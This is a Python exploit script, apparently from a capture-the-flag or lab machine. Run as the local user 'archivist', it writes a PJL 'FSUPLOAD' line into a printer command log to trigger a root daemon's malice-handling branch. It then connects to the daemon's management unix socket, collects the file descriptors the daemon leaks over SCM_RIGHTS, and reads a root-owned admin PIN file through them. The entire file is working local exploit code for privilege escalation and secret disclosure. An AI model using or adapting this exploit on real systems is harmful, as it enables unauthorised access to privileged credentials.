#!/usr/bin/env python3
# Runs ON the target as archivist. Connects to the root daemon's mgmt socket,
# trips its "malice" branch, and receives the leaked file descriptors via
# SCM_RIGHTS. The root-opened fd to admin_pins.conf is then readable by us.
import socket, os, array

SOCK = "/run/paperwork/mgmt.sock"
LOG  = "/home/archivist/printer/logs/commands.log"

# 1. Make sure the log contains an FS* keyword so scan_for_malice() returns True
#    (the daemon truncates the log after each trigger, so re-arm it every run).
try:
    with open(LOG, "a") as f:
        f.write('@PJL FSUPLOAD NAME="0:/x"\n')
except Exception as e:
    print("[!] could not write log (may still be armed):", e)

# 2. Connect to the daemon's unix socket (group is archivist, so we may connect)
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect(SOCK)

# 3. Receive the normal message plus any ancillary SCM_RIGHTS payload (the fds)
fds = array.array("i")
maxfds = 10
msg, ancdata, flags, addr = s.recvmsg(4096, socket.CMSG_LEN(maxfds * fds.itemsize))
print("[*] message:", msg)

for level, ctype, cdata in ancdata:
    if level == socket.SOL_SOCKET and ctype == socket.SCM_RIGHTS:
        cdata = cdata[: len(cdata) - (len(cdata) % fds.itemsize)]
        fds.frombytes(cdata)

print("[*] received fds:", list(fds))
if not fds:
    print("[!] no fds received -> daemon took the SYSTEM_CLEAN branch; log was not seen as malicious")

# 4. Read each leaked fd; one of them is the root-opened admin_pins.conf
for fd in fds:
    try:
        data = os.pread(fd, 4096, 0)
        print(f"----- fd {fd} -----")
        print(data.decode(errors="replace"))
    except Exception as e:
        print(f"[!] fd {fd} read failed: {e}")
    finally:
        try:
            os.close(fd)
        except Exception:
            pass

s.close()
